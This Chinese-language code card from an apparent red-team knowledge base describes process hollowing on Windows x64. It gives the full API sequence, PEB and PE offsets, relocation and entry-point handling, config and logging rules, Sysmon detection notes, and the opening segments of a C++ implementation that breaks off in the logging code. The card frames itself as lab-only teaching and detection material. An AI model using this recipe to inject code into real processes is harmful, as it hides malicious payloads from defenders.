# Process Hollowing 映像替换（R-C2X-20）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64） ｜ 依赖与版本：Windows SDK 10.0.22621、MSVC 19.3x、`kernel32.lib`、`ntdll.dll`（运行时 `GetProcAddress` 解析） ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机；由本卡以 `CREATE_SUSPENDED` 自行创建 `<HOST_EXE>` 子进程，禁止对系统进程或第三方进程操作；`<HOST_EXE>` 与 `<PAYLOAD_PE>` 均为自备无害测试 PE 且同为 PE32+/AMD64 ｜ 动作：CreateProcessW(CREATE_SUSPENDED) → NtQueryInformationProcess(ProcessBasicInformation) → NtReadVirtualMemory(PEB+0x10 ImageBaseAddress) → NtUnmapViewOfSection → VirtualAllocEx(原基址, SizeOfImage) → WriteProcessMemory(PE 头与各节) → VirtualProtectEx 按节降权 → GetThreadContext/SetThreadContext(Rcx=入口点) → ResumeThread → 等待与退出码判读 ｜ 占位符：`<HOST_EXE>`、`<PAYLOAD_PE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-20 的完整可编译 C++17 单文件实现，源文件保存为 `ProcessHollowing.cpp`（UTF-8 无 BOM）。程序按经典 Process Hollowing 调用链在**自己创建的挂起子进程**中替换映像：以 `CREATE_SUSPENDED` 启动 `<HOST_EXE>` → `NtQueryInformationProcess(ProcessBasicInformation)` 取 `PebBaseAddress` → `NtReadVirtualMemory` 读 `PEB+0x10` 的 `ImageBaseAddress` → `NtUnmapViewOfSection` 解除宿主原映像映射 → 在原基址 `VirtualAllocEx` 申请 `SizeOfImage` 字节 → 按节写入 `<PAYLOAD_PE>` 的 PE 头与各节并按节设置保护 → 无外部导入校验、必要时按 `IMAGE_DIRECTORY_ENTRY_BASERELOC` 做重定位 → `GetThreadContext` 取上下文并写 `Rcx` 为入口地址 → `SetThreadContext` → `ResumeThread` → 等待子进程结束并读退出码。程序不接触任何既存进程，不打开 `<TARGET_PID>`，不对系统进程或第三方进程操作。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：4 个占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，`stderr` 输出 JSON Lines，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡只使用 D02 已登记的占位符：`<HOST_EXE>`（path，默认 `./host/demo-host.exe`）、`<PAYLOAD_PE>`（path，默认 `./payload/demo.exe`）、`<LOG_LEVEL>`（enum，默认 `INFO`）、`<CONFIG_FILE>`（默认 `./cskf.json`）。编译期默认值只是占位符：正式运行必须由命令行、环境变量或 JSON 显式提供 `<HOST_EXE>` 与 `<PAYLOAD_PE>`，且路径不得落在系统目录或 Program Files 下；只有宏默认值可用或命中系统目录护栏时退出 1（`E_ARG`）。

安全边界与输入条件：

- 子进程由本卡挂起创建，`<HOST_EXE>` 与 `<PAYLOAD_PE>` 都是操作者自备的无害测试文件（例如自行编译的空控制台 EXE 与只写日志退出的测试 EXE）；本卡不提供载荷 PE、不提交二进制或样例 PE，也不连接 C2、不下载文件、不绕过 EDR。禁止对系统进程、PPL/受保护进程、第三方软件或生产主机操作。
- 位数必须一致：源码要求本程序、`<HOST_EXE>` 与 `<PAYLOAD_PE>` 均为 PE32+ / `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），可选头 `Magic = 0x20B`。32 位宿主、WOW64 宿主或托管程序集都不在本卡范围，校验阶段退出 3（`E_VERIFY`）。
- x64 下重定位与 ASLR 的前提：宿主按 ASLR 随机基址加载，`<HOST_EXE>` 的 `ImageBaseAddress` 在运行前未知，只能从挂起子进程的 PEB 读取，不能硬编码。写入位置固定为宿主原基址；若 `<PAYLOAD_PE>` 的首选 `ImageBase` 与该基址不同（`delta = 宿主基址 - 载荷首选基址` 非 0），必须按 `IMAGE_DIRECTORY_ENTRY_BASERELOC` 逐项修正绝对地址，否则载荷内的全局指针与字符串地址会指向错误位置；若载荷已剥离重定位表或含不支持的重定位类型，退出 3（`E_VERIFY`）。同一基址写入（`delta = 0`）时无需重定位。
- 导入表约束：本卡**不解析导入表、不构造 IAT**，要求 `<PAYLOAD_PE>` 为无外部导入（导入目录与延迟导入目录均为空、无 CLR 头）的最小测试 PE，例如只用静态链接运行时或直接调用系统 DLL 的测试程序；若导入目录非空，退出 3（`E_VERIFY`），需扩展 `LoadLibraryA`/`GetProcAddress` 解析后才能加载。
- 异常清理：在 `ResumeThread` 成功之前任何一步失败，子进程都仍在挂起态，代码通过守卫调用 `TerminateProcess` 并等待其退出，再关闭进程与线程句柄，不留挂起进程；`ResumeThread` 之后等待超时或失败时，同样终止本卡创建的测试子进程并退出 2（`E_TIMEOUT` 或 `E_INTERNAL`）。

## 调用链关键约定与易错点

1. **`CREATE_SUSPENDED` 下的进程状态**：`CreateProcessW` 带 `CREATE_SUSPENDED` 返回时，进程对象、地址空间、PEB 与主线程已建立，主线程停在用户态启动流程 `ntdll!LdrpInitializeProcess` 之前，尚未解析导入表、尚未执行宿主入口点。必须先完成解映射、写入与上下文修改，再 `ResumeThread`。挂起计数为 1；`ResumeThread` 返回旧计数 1 才是预期，返回 0 表示线程未被挂起，返回 `(DWORD)-1` 表示失败。
2. **`PROCESS_BASIC_INFORMATION` 与 PEB 偏移**：`NtQueryInformationProcess(ProcessBasicInformation = 0)` 在 x64 上返回 0x30 字节结构：`ExitStatus`(+0x00, 4B)、`PebBaseAddress`(+0x08, 8B)、`AffinityMask`(+0x10, 8B)、`BasePriority`(+0x18, 4B)、`UniqueProcessId`(+0x20, 8B)、`InheritedFromUniqueProcessId`(+0x28, 8B)。缓冲区过小返回 `STATUS_INFO_LENGTH_MISMATCH`（`0xC0000004`）；`NTSTATUS` 为负表示失败，成功为 `STATUS_SUCCESS`（`0`）。x64 PEB 的 `ImageBaseAddress` 在 `PEB+0x10`（32 位是 `+0x08`），用 `NtReadVirtualMemory` 从子进程读 8 字节，不能读本进程 PEB，也不能把结构体当成本地 PEB 直接解引用；读取前句柄需 `PROCESS_QUERY_INFORMATION | PROCESS_VM_READ`（`0x410`）。
3. **`NtUnmapViewOfSection` 解除原映像**：以子进程句柄与 `Peb.ImageBaseAddress` 调用 `NtUnmapViewOfSection(hProcess, imageBase)`，等价于经典实现的 `ZwUnmapViewOfSection`。成功后该基址成为空闲区间；失败返回负 `NTSTATUS`，常见有 `STATUS_NOT_MAPPED_VIEW`（`0xC0000019`，目标区间不是已映射视图）与 `STATUS_ACCESS_DENIED`（`0xC0000022`）。本卡要求解映射成功才继续，不回退到“原地覆盖已映射节”：后者会触发写时复制与内存保护冲突。
4. **原基址分配与权限**：`VirtualAllocEx(hProcess, hostImageBase, SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)` 需要 `PROCESS_VM_OPERATION`（`0x8`）；若返回地址不等于 `hostImageBase`，说明原基址已被占用，本卡释放该分配并退出 2，不做跨基址改写（否则还需同步改写 `PEB.ImageBaseAddress`）。`SizeOfImage` 取自 `<PAYLOAD_PE>` 可选头 +0x38，须与 `SectionAlignment` 对齐、落在 0x1000–64 MiB 之间。随后 `WriteProcessMemory` 需要 `PROCESS_VM_WRITE | PROCESS_VM_OPERATION`（`0x28`），逐次核对 `lpNumberOfBytesWritten` 防止短写。
5. **写入 PE 头与各节的正确顺序**：先做本地 PE 校验与映像拼装（`std::vector<unsigned char>` 字节向量，大小 `SizeOfImage`，零初始化），再按序写远程：① 文件偏移 0 起 `SizeOfHeaders` 字节写入 `hostImageBase + 0`，覆盖 DOS 头、`e_lfanew` 处的 `PE\0\0` 签名、COFF 头、可选头与节表；② 逐节写 `hostImageBase + VirtualAddress`，长度为 `align_up(max(VirtualSize, SizeOfRawData), SectionAlignment)`，数据来自本地映像缓冲（Raw 之后未初始化的 BSS 与对齐填充保持 0）；③ 用 `VirtualProtectEx` 把头部降为 `PAGE_READONLY`，各节按 `IMAGE_SCN_MEM_EXECUTE` / `IMAGE_SCN_MEM_READ` / `IMAGE_SCN_MEM_WRITE` 映射为 `PAGE_EXECUTE_READ`、`PAGE_EXECUTE_READWRITE`、`PAGE_READONLY`、`PAGE_NOACCESS` 等；④ `FlushInstructionCache`。不能把整块 `PAGE_READWRITE` 留在可执行节上：既触发 DEP，也形成异常大的可写可执行私有页。各节 `PointerToRawData + SizeOfRawData` 不得越出文件长度，`VirtualAddress + 对齐后大小` 不得越出 `SizeOfImage`。
6. **重定位表处理条件**：写入基址恒为 `hostImageBase`，载荷首选基址为 `OptionalHeader.ImageBase`（PE32+ 可选头 +0x18）。`delta = (int64_t)hostImageBase - (int64_t)payload.ImageBase` 为 0 时无需重定位；非 0 时遍历 `DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC]`（索引 5，可选头 +0x98）：每个 `IMAGE_BASE_RELOCATION` 块头为 `VirtualAddress`(+0, 4B) 与 `SizeOfBlock`(+4, 4B)，块头后每 2 字节一项，高 4 位是类型、低 12 位是页内偏移。`IMAGE_REL_BASED_ABSOLUTE`（0）跳过，`IMAGE_REL_BASED_DIR64`（10）把该 8 字节值加 `delta`，其余类型本卡拒绝。重定位在本地映像缓冲上完成，避免反复远程读写；块长度非法、越出 `SizeOfImage` 或重定位表缺失均退出 3（`E_VERIFY`）。
7. **入口点、上下文与恢复**：`AddressOfEntryPoint` 在 PE32+ 可选头 +0x10，入口地址 `EA = hostImageBase + AddressOfEntryPoint`。`GetThreadContext(hThread, &ctx)` 使用 `CONTEXT_FULL`，随后写 `ctx.Rcx = EA` 并 `SetThreadContext`，再 `ResumeThread`。这是 x64 经典 Process Hollowing 的写法：`Rcx` 承载用户态启动例程的入口参数，同时本卡写入位置就是宿主原基址、`PEB.ImageBaseAddress` 与之保持一致，加载器按可选头 `AddressOfEntryPoint` 计算的入口也等于 `EA`。不同 Windows 版本上挂起主线程的初始 `Rip` 与加载器重算入口时机存在差异，本卡未在靶场实测，需按「预期行为与失败分支」核对；若目标启用 CFG/CET/ACG 等缓解策略，私有可执行页可能被拦截，属未实测分支。
8. **等待与退出码判读**：`ResumeThread` 后 `WaitForSingleObject(hProcess, wait_ms)` 等待子进程终止；`WAIT_OBJECT_0` 再用 `GetExitCodeProcess` 读取退出码，0 记为成功，非 0 记为 2（`E_INTERNAL`）并附退出码。超时（`WAIT_TIMEOUT`）或 `WAIT_FAILED` 时，程序 `TerminateProcess` 本卡创建的测试子进程并等待回收，退出 2（`E_TIMEOUT` 或 `E_INTERNAL`），避免残留受篡改的测试进程。`STILL_ACTIVE`（259）只在未等待成功时用于歧义说明，不用作载荷成功判据。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<HOST_EXE>` | path，默认 `./host/demo-host.exe`；长度 ≤260 字符；不提交二进制 | `host_exe` | `CSKF_HOST_EXE` | `CSKF_HOST_EXE_DEFAULT` | `--host` | 由本卡挂起创建的自备无害宿主 PE，须为 AMD64 PE32+ 且不在系统目录 |
| `<PAYLOAD_PE>` | path，默认 `./payload/demo.exe`；≤64 MiB；不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload` | 写入宿主地址空间的自备无害测试 PE，须为 AMD64 PE32+ 且无外部导入 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有的程序选项（不是 D02 占位符）：`--wait-ms 100..600000`（默认 `5000`，只从命令行读取）、`--selftest`（只校验配置合并、PE 头解析与日志格式，不调用 `CreateProcessW` 及任何进程操作 API）、`--help`（打印用法退出 0）。正式运行时 `<HOST_EXE>` 与 `<PAYLOAD_PE>` 至少有一处来自命令行、环境变量或 JSON；只有编译期默认值可用时退出 1（`E_ARG`）。`--wait-ms abc` 归参数错误退出 1，`CSKF_*` 中 JSON 字段类型不符归 3（`E_VERIFY`）。

隔离靶场用的 `cskf.json` 示例（仅这三个字段）：

```json
{
  "host_exe": "./host/demo-host.exe",
  "payload_pe": "./payload/demo.exe",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`host_exe` 与 `payload_pe` 换成操作者自备无害测试 PE，均须为 AMD64 PE32+，且路径不得位于系统目录或 Program Files；该文件不含真实地址、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供（Windows 下 `main(int, char**)` 的命令行与环境变量按 ANSI 代码页传入）。
检测/噪声：读取配置文件本身不产生目标侧改动；配置内容不写入日志（`config.loaded` 只含规范化路径与日志级别），未知字段只记一次计数告警，不打印字段名与字段值。

注入示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：PowerShell `$env:CSKF_HOST_EXE='C:\CSKF\lab\demo-host.exe'; $env:CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe'; $env:CSKF_LOG_LEVEL='DEBUG'`，Bash `export CSKF_HOST_EXE='C:\CSKF\lab\demo-host.exe' CSKF_PAYLOAD_PE='C:\CSKF\lab\demo.exe' CSKF_LOG_LEVEL=DEBUG`；编译宏示例 `cl ... /DCSKF_HOST_EXE_DEFAULT=\"C:\\CSKF\\lab\\demo-host.exe\" /DCSKF_PAYLOAD_PE_DEFAULT=\"C:\\CSKF\\lab\\demo.exe\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--payload p2.exe` 覆盖 `CSKF_PAYLOAD_PE=p1.exe`，后者覆盖 JSON 的 `payload_pe` 与宏默认值；`--selftest` 可在不创建子进程的前提下确认最终取值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `hollow`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`pe.host`、`pe.payload`、`api.resolved`、`create.suspended`、`pbi.ok`、`peb.read`、`unmap.ok`、`alloc.ok`、`image.ready`、`write.headers`、`write.section`、`protect.ok`、`flush.ok`、`context.ok`、`thread.resumed`、`process.exited`、`terminate.ok`。

一条虚构的成功流程日志示例（时间戳、路径、基址与字节数均为示意值，不是实测输出；实际日志中反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"hollow","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: host=C:\\CSKF\\lab\\demo-host.exe payload=C:\\CSKF\\lab\\demo.exe wait_ms=5000 log_level=INFO selftest=0"}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"hollow","event":"pe.payload","session_id":"","task_id":"","rc":0,"msg":"payload PE32+ AMD64 verified: size_of_image=0x10000 sections=4 entry_rva=0x1000 reloc_delta=0"}
{"ts":"2026-12-22T08:00:00.131Z","level":"INFO","component":"hollow","event":"create.suspended","session_id":"","task_id":"","rc":0,"msg":"host created suspended: pid=1234 tid=2345"}
{"ts":"2026-12-22T08:00:00.133Z","level":"INFO","component":"hollow","event":"peb.read","session_id":"","task_id":"","rc":0,"msg":"PEB ImageBaseAddress read: peb=0x80000 field=0x80010 image_base=0x140000000"}
{"ts":"2026-12-22T08:00:00.136Z","level":"INFO","component":"hollow","event":"unmap.ok","session_id":"","task_id":"","rc":0,"msg":"original image unmapped: base=0x140000000 ntstatus=0x0"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"hollow","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"remote image allocated at original base: base=0x140000000 size=0x10000 protect=PAGE_READWRITE"}
{"ts":"2026-12-22T08:00:00.145Z","level":"INFO","component":"hollow","event":"write.headers","session_id":"","task_id":"","rc":0,"msg":"PE headers written","bytes":1024}
{"ts":"2026-12-22T08:00:00.148Z","level":"INFO","component":"hollow","event":"thread.resumed","session_id":"","task_id":"","rc":0,"msg":"main thread resumed: entry=0x140001000 prev_suspend_count=1"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"hollow","event":"process.exited","session_id":"","task_id":"","rc":0,"msg":"child exited: exit_code=0"}
```
条件：日志中的路径与地址只用于说明字段含义，不记入正式卡文档或提交记录；`stderr` 重定向到文件时只保留在当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志只含路径、PE 元信息、基址、NTSTATUS、Win32 错误码、读写字节数与退出码，不写 PE 内容、哈希原文或任何凭据；按 D02 第 4.3 节脱敏。

下面给出完整、自包含、可直接用 MSVC x64 编译的单文件 C++17 源码（不依赖自定义头文件，不在源码中硬编码真实地址与占位符对应值）。

条件：仅在已授权隔离靶场或自有测试虚拟机使用；`<HOST_EXE>` 与 `<PAYLOAD_PE>` 均为操作者自备无害 AMD64 PE32+ 测试文件，位于非系统目录，位数一致且载荷无外部导入；运行前可用 `--selftest` 做离线校验；禁止对系统进程、PPL/受保护进程、第三方进程或生产主机运行，禁止提交编译产物、样例 PE 与真实恶意载荷。
检测/噪声：一次成功运行产生 Sysmon 1/4688（`<HOST_EXE>` 挂起创建）、10（本程序打开子进程，掩码含 `PROCESS_QUERY_INFORMATION|PROCESS_VM_READ` 与后续 `PROCESS_VM_OPERATION|PROCESS_VM_WRITE`）、25（ProcessTampering，若 Sysmon 版本与配置覆盖），并伴随 `NtUnmapViewOfSection`、`VirtualAllocEx`、跨进程写入、`SetThreadContext` 与模块/映像哈希不一致；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHollowing.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `ProcessHollowing.exe`，编译产物不提交）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `ProcessHollowing.cpp`。

### 1. 文件头、编译期默认值与 ntdll/PEB 布局常量

本段给出 `ProcessHollowing.cpp` 的编译前提、头文件、四个编译期占位符默认宏，以及后续各段共用的 NTSTATUS 常量、x64 `PROCESS_BASIC_INFORMATION`/PEB 偏移和 ntdll 函数指针类型。它不执行任何系统调用，只提供编译期布局与默认值；四个宏仅在命令行、环境变量与 JSON 都未提供时兜底，正式运行会被 `merge_config` 判定为未显式设置并退出 1。

```cpp
// ProcessHollowing.cpp 第 1/11 段：文件头、编译期默认值与 ntdll/PEB 布局常量
// Process Hollowing 映像替换 — R-C2X-20；自备无害 AMD64 PE32+ 测试文件，仅挂起创建自有子进程。
// 依赖 Windows SDK 10.0.22621 / MSVC 19.3x / kernel32.lib；ntdll 导出运行时解析。
// 编译：cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessHollowing.cpp kernel32.lib
// 头文件分两组：windows.h/winnt.h 提供 Win32 API 与 IMAGE_* PE 结构定义；以下标准库
// 分别提供 max/align、毫秒时钟、定宽整数、snprintf/日志写、getenv/strtoul、memcpy/strcmp、
// gmtime_s、宽字符比较、文件读取、map 字段表、字符串与字节向量。
#include <windows.h>
#include <winnt.h>
#include <algorithm>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwchar>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>

// 四个默认宏对应 D02 占位符 <HOST_EXE>、<PAYLOAD_PE>、<LOG_LEVEL>、<CONFIG_FILE>；
// 可在编译命令行用 /DCSKF_*_DEFAULT=... 覆盖，未覆盖时下列值仅用于编译通过。
// 编译期默认值只是 D02 占位符；正式运行须由命令行 / CSKF_* 环境变量 / JSON 显式提供。
#ifndef CSKF_HOST_EXE_DEFAULT
#define CSKF_HOST_EXE_DEFAULT "./host/demo-host.exe"  // <HOST_EXE> 占位符默认值，不含真实主机路径
#endif
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"  // <PAYLOAD_PE> 占位符默认值，不含真实载荷路径
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"  // <LOG_LEVEL> 默认 INFO
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"  // <CONFIG_FILE> 默认 ./cskf.json
#endif

// 匿名命名空间：内部链接，避免污染全局符号；所有实现仅本翻译单元可见。
namespace {
// NTSTATUS 成功/失败码与 D02 限制常量。取值来源：WDK/NTSTATUS 公开值，以及 D02 对
// <PAYLOAD_PE>（≤64 MiB）、path（≤260 字符）与 <CONFIG_FILE>（≤1 MiB）的约束；
// NTSTATUS 为 32 位有符号 LONG，最高位为 1 表示失败（负值）。
using NTSTATUS = LONG; // 32 位有符号；负数表示失败，0 为 STATUS_SUCCESS
// STATUS_SUCCESS：0，唯一表示成功
constexpr NTSTATUS kOk = 0x00000000L;
// STATUS_INFO_LENGTH_MISMATCH：PBI 缓冲区不足时 ntdll 返回的状态码，保留作语义对照
constexpr NTSTATUS kInfoLenMismatch = static_cast<NTSTATUS>(0xC0000004L);
// STATUS_INVALID_HANDLE：句柄无效，按权限类失败归 E_PERM
constexpr NTSTATUS kInvalidHandle = static_cast<NTSTATUS>(0xC0000008L);
// STATUS_INVALID_PARAMETER：保留作对照的常见失败码，当前流程不直接比对
constexpr NTSTATUS kInvalidParam = static_cast<NTSTATUS>(0xC000000DL);
// STATUS_NOT_MAPPED_VIEW：目标区间不是已映射视图，解映射失败时在日志中标注
constexpr NTSTATUS kNotMappedView = static_cast<NTSTATUS>(0xC0000019L);
// STATUS_ACCESS_DENIED：访问被拒，归 E_PERM(4)
constexpr NTSTATUS kAccessDenied = static_cast<NTSTATUS>(0xC0000022L);
constexpr ULONG kProcessBasicInformation = 0; // PROCESSINFOCLASS 第 0 项
constexpr uint64_t kMaxFileBytes = 64ULL * 1024 * 1024; // D02 <PAYLOAD_PE> ≤64 MiB
// kMaxPathChars=260 来自 D02 path 约束；kMaxConfigBytes=1 MiB 来自 <CONFIG_FILE> 上限。
constexpr size_t kMaxPathChars = 260, kMaxConfigBytes = 1024 * 1024;

// x64 PROCESS_BASIC_INFORMATION 布局（sizeof=0x30）：
// ExitStatus +0x00(4)、PebBaseAddress +0x08(8)、AffinityMask +0x10(8)、
// BasePriority +0x18(4)、UniqueProcessId +0x20(8)、InheritedFromUniqueProcessId +0x28(8)。
// 显式按 8 字节对齐并压栈保存原对齐，使字段偏移与 x64 ABI 一致；
// 结构体由 NtQueryInformationProcess 填充，本程序只读取 PebBaseAddress，不整体回写。
#pragma pack(push, 8)  // 压栈保存当前对齐设置，弹栈后恢复
struct MyPbi {
    NTSTATUS ExitStatus; PVOID PebBaseAddress; ULONG_PTR AffinityMask;
    LONG BasePriority; ULONG_PTR UniqueProcessId; ULONG_PTR InheritedFromUniqueProcessId;
};
#pragma pack(pop)
// 编译期断言：结构体因对齐或字段类型变化偏离 0x30 字节时直接编译失败。
static_assert(sizeof(MyPbi) == 0x30, "x64 PBI layout");  // 布局不匹配时编译失败
// x64 PEB：+0x02 BeingDebugged、+0x08 Mutant、+0x10 ImageBaseAddress(8B)；32 位 PEB 在 +0x08。
constexpr SIZE_T kPebImageBaseOffsetX64 = 0x10;

// 运行时解析 ntdll 导出，避免链 ntdll.lib。
// 三个导出原型按 WDK 声明：形参依次为进程句柄、信息类/缓冲区/长度/返回长度，
// 或进程句柄/源地址/目标缓冲/长度/实读长度；返回 NTSTATUS，NTAPI 在 x64 下与默认调用约定一致。
using FnQueryInfo = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
// NtReadVirtualMemory(HANDLE, PVOID BaseAddress, PVOID Buffer, SIZE_T, PSIZE_T)
using FnReadMem = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
// NtUnmapViewOfSection(HANDLE, PVOID BaseAddress)
using FnUnmapView = NTSTATUS(NTAPI*)(HANDLE, PVOID);
// NtApi 汇总三个函数指针；任一为空即由 resolve_nt 返回失败（E_INTERNAL，退出 2）。
struct NtApi { FnQueryInfo query = nullptr; FnReadMem read = nullptr; FnUnmapView unmap = nullptr; };
```
条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可在 `cl` 命令行用 `/DCSKF_*_DEFAULT=...` 覆盖四个默认宏，默认值只作隔离靶场占位符。
检测/噪声：无独立行为，随主流程（主注入流程 run_hollow）触发；本段只有编译期声明与宏，运行时不产生文件、进程或网络事件。

### 2. JSON Lines 日志与错误码格式化

本段实现 `stderr` 上的 JSON Lines 输出与错误文本工具：按 `g_log_level` 过滤日志，把 `msg`/`err` 转义后拼成 D02 第 4 节字段，并用 `hex64`、`win_err`、`nt_err`、`nt_rc` 统一数值格式与 NTSTATUS 退出码归类。输入是各阶段事件名、级别、结果码与消息，输出为单行 JSON 对象；级别非法时 `level_value` 返回 -1，日志被丢弃，配置阶段则据此报 `E_ARG`。

```cpp
// ProcessHollowing.cpp 第 2/11 段：JSON Lines 日志与错误码格式化
// ---------- 日志（D02 第 4 节：stderr 上的 JSON Lines） ----------
// g_log_level：全局日志过滤阈值，0=DEBUG、1=INFO、2=WARN、3=ERROR；初始 INFO，
// merge_config 成功解析 <LOG_LEVEL> 后覆盖。低于阈值的日志在 emit_log 入口直接丢弃。
int g_log_level = 1; // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
// level_value：把级别名字符串转换为 0..3 的比较值。输入 lv 为配置值或日志调用常量；
// 返回 0..3；无法识别返回 -1，merge_config 据此报 E_ARG，emit_log 据此丢弃非法级别日志。
int level_value(const char* lv) {
    if (!std::strcmp(lv, "DEBUG")) return 0;  // DEBUG：最低级别，全部输出
    if (!std::strcmp(lv, "INFO")) return 1;  // INFO：默认级别
    if (!std::strcmp(lv, "WARN")) return 2;  // WARN：仅告警与错误
    if (!std::strcmp(lv, "ERROR")) return 3;  // ERROR：仅错误
    return -1;  // 未知级别返回 -1
}
// json_escape：把 msg/err 文本转义为 JSON 字符串内容（不含外层引号）。输入为任意字节串，
// 返回转义后的字符串；按 RFC 8259 转义引号、反斜杠、换行、回车、制表符与其余 <0x20 控制字符，
// 其他字节（含 UTF-8 多字节序列）原样保留。不抛异常，调用方不单独检查转义结果。
std::string json_escape(const std::string& s) {
    std::string o; o.reserve(s.size() + 16);  // 预留扩容空间，减少逐字节追加时的重分配
    for (unsigned char c : s) {  // 按无符号字节遍历，避免高位字节被当作负字符
        if (c == '"' || c == '\\') { o += '\\'; o += static_cast<char>(c); }  // 双引号与反斜杠前加反斜杠
        else if (c == '\n') o += "\\n";  // 换行转义为 \n
        else if (c == '\r') o += "\\r";  // 回车转义为 \r
        else if (c == '\t') o += "\\t";  // 制表符转义为 \t
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); o += b; }  // 其余 C0 控制字符转成 \u00xx
        else o += static_cast<char>(c);  // 可打印字节与 UTF-8 多字节原样保留
    }
    return o;
}
// utc_now_ms：生成 D02 要求的 RFC 3339 UTC 毫秒时间戳，格式 YYYY-MM-DDTHH:MM:SS.mmmZ。
// 输入为系统时钟，返回带 Z 后缀的字符串；固定 UTC，不使用本地时区。
// gmtime_s 在当前平台入参有效，失败概率极低，这里不设回退。
std::string utc_now_ms() {
    auto now = std::chrono::system_clock::now();  // 取系统时钟当前时刻
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()) % 1000;  // 取秒内毫秒余数（0..999）
    std::time_t t = std::chrono::system_clock::to_time_t(now);
    std::tm utc{}; gmtime_s(&utc, &t); // MSVC CRT：UTC，不使用本地时区
    char b[64];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",  // 年份需 +1900、月份需 +1；毫秒按三位补零
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday, utc.tm_hour,
                  utc.tm_min, utc.tm_sec, static_cast<long long>(ms.count()));
    return b;
}
// emit_log：按 D02 第 4 节向 stderr 输出一行 JSON Lines。输入 level（级别名）、event（事件名）、
// rc（0..4 结果码）、msg（短句）、可选 err（非空才写）与 bytes（>=0 才写）；无返回值。
// 失败分支：级别低于 g_log_level 时不输出；stderr 写失败不改变程序退出码与流程。
void emit_log(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1) {
    if (level_value(level) < g_log_level) return;  // 级别过滤：级别数值小于 g_log_level 的日志直接返回、不输出
    std::string line = "{\"ts\":\"" + utc_now_ms() + "\",\"level\":\"" + level +  // 按固定字段顺序拼 ts、level、component=hollow、event、空 session_id/task_id、rc、msg
        "\",\"component\":\"hollow\",\"event\":\"" + event +
